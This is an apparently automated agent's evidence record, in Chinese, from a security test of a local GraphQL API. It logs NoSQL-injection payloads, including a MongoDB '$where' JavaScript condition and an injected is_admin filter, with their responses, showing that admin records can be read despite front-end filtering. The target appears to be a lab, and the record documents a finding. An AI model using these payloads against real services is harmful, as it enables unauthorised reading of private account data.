# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体：http://127.0.0.1:5003/api/users（GraphQL，POST，Content-Type: application/json）。动作与观测（同一入口，仅改 search 一个变量）：\n1) search={\"is_admin\": true} → HTTP 200，body 238 字节，users 返回 admin/admin@heytheregotrythis.com 与 admin2/admin2@goodyoutriedsomethingelse.com 两条 is_admin 记录（flag 分别 null、\"\"），tool_call call_7cb8a9f4f9cb47e7989b1c87 / item 1451。\n2) search=\"{}\" → HTTP 200，body 553 字节，返回全部 5 条：admin、admin2、user1、user2、user3，作为空过滤对照（item 1456）。\n3) search={\"username\":\"admin\"} → HTTP 200，body 125 字节，仅返回 admin（item 1461）。\n4) search={\"__raw__\":{\"$where\":\"this.username=='admin'\"}} → HTTP 200，body 125 字节，仅返回 admin，证明 Mongo $where 服务端 JS 通道可用（item 1466）。\n对照基线：前端默认 search={\"email\":{\"$regex\":\".*@heytheregotrythis.com\"},\"is_admin\":false} 仅返回 user1-3，不含 admin。\n控制含义：search 参数由服务端 json.loads 后展开进 MongoEngine 查询，客户端可任意指定 is_admin 过滤、精确字段匹配乃至 $where JS 条件，从而绕过前端 is_admin:false 的隐藏逻辑，稳定读取 admin 账号记录；这是 IDOR/过滤绕过（越权读取 admin）的完整可复现证据。","evidence_id":"admin.bypass_verified","identifier":"save_admin_record_exposure","tool_call_id":"call_7cb8a9f4f9cb47e7989b1c87","tool_name":"do_http_request"}
```

